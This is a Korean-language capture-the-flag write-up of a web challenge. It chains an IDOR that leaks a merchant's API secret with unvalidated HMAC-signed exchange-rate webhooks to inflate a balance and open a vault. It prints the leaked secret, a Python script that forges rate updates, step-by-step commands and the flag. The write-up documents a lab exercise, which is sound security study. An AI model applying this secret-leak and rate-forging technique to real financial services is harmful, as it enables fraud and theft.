# Triangular Debt

- 분야: Web (도메인: fin)
- 점수: 235
- 플래그: `LISATHON{1d0r_k1t_un4uth0r1z3d_r4t3_tr14ngl3}`
- 풀이 시각: 2026-12-12 09:32~09:35 KST, 요청 약 13회(0.5초 간격)
- 원본 기록: `web/triangular/notes.md`

## 문제 요약

`https://triangular.ctf.schlisa.org`. $1,000로 시작해 USD 환산 평가액 $1,000,000을 만들면 `/vault`가 열린다. 환율은 머천트가 HMAC 서명한 webhook으로 게시한다. 세션은 `X-Session` 헤더(uuid4).

## 핵심 원리

두 결함의 연결.

1. IDOR: `/merchant/{id}/kit`(welcome kit)가 요청자 확인 없이 머천트 번호만으로 남의 kit을 내준다. kit에 그 머천트의 API secret이 들어 있다.
2. 서명만 맞으면 환율을 범위·변동폭 검증 없이 즉시 반영하고, 거래와 평가가 같은 조작 가능한 환율을 쓴다. 환율 게시 권한이 있는 머천트(rate_publisher)의 secret으로 USD/EUR를 크게 올려 싸게 사고, 환율을 원래대로 돌리면 평가액이 폭증한다.

## 풀이 과정

1. 정찰: `GET /`, `/rates`, `/balance`, `/webhook/test-vector`. 환율은 USD/EUR 0.92, USD/GBP 0.8, USD/JPY 150, JPY/GBP 0.8/150으로 교차환율이 일관되어 순수 삼각 차익은 없었다. test-vector의 demo secret으로 canonical JSON(`sort_keys`, 구분자 `(',',':')`) 서명을 재현해 서명 형식을 확인했다(`solve.py`의 assert).
2. kit IDOR: `GET /merchant/1/kit`, `/merchant/2/kit`(id 0은 not found, 1~2만 조회하고 스윕은 하지 않음). 세션이나 소유자 검사 없이 kit이 나왔다.
   - #1 Baltic Amber Traders, role merchant, 권한 페어 없음
   - #2 Helvetia Precious Metals AG, role rate_publisher, 권한 페어 USD/EUR, secret `mk_b41d...e5f6`
3. 환율 조작 → 매수 → 원복:
   - `pump`: merchant 2 secret으로 USD/EUR=2000.0(ts=now)을 서명해 게시 → accepted
   - `buy`: USD 1000 → EUR 2,000,000
   - `reset`: USD/EUR=0.92 재게시 → 평가액 2,173,913 USD
   - `vault`: 플래그

핵심 코드(`solve.py` 발췌):

```python
SECRET = b"mk_b41d7e2f9a0c43d8b6e5f1a2c3d4e5f6"  # merchant 2 (rate_publisher, USD/EUR) via kit IDOR

def canon(b): return json.dumps(b, sort_keys=True, separators=(",", ":"))

# sanity: reproduce test vector
tv = {"merchant_id":1,"pair":"USD/EUR","rate":0.92,"ts":1700000000}
assert hmac.new(b"demo-secret-for-test-vector", canon(tv).encode(), hashlib.sha256).hexdigest() \
    == "fe1cd6642a8c62eb6fe4355e7c2d12d2a12be7683fb414eef4ebfcde7f13538b"

def publish(rate, ts):
    b = {"merchant_id":2,"pair":"USD/EUR","rate":rate,"ts":ts}
    sig = hmac.new(SECRET, canon(b).encode(), hashlib.sha256).hexdigest()
    return req("POST", "/webhook/rates", b, {"X-Signature": sig})

if step == "pump":   publish(2000.0, int(time.time()))
if step == "reset":  publish(0.92, int(time.time()))
if step == "buy":    req("POST", "/trade", {"from":"USD","to":"EUR","amount":1000})
if step == "vault":  req("GET", "/vault")
```

## 재현 명령

```bash
py -3.13 solve.py pump
py -3.13 solve.py buy
py -3.13 solve.py reset
py -3.13 solve.py vault
```

`session.txt`에 세션 id(uuid4)가 있어야 한다. kit 조회(`GET /merchant/{1,2}/kit`) 요청은 스크립트에 없고 노트에만 기록되어 있다.

## 검증

노트 기록: pump 응답 accepted, buy 후 EUR 2,000,000, reset 후 평가액 2,173,913 USD, vault 응답에서 플래그.

원본 응답 캡처 파일은 이 폴더에 없다. `solve.py`가 응답을 화면에만 출력해서 저장된 로그가 없다.

## 미확인(노트 기록)

merchant 1(권한 페어 없음)의 secret으로도 게시가 되는지는 확인하지 않았다. 플래그 이름의 "unauthorized rate"가 이 부분을 가리키는지도 확인되지 않았다.

## 전체 스크립트

- `web/triangular/solve.py`
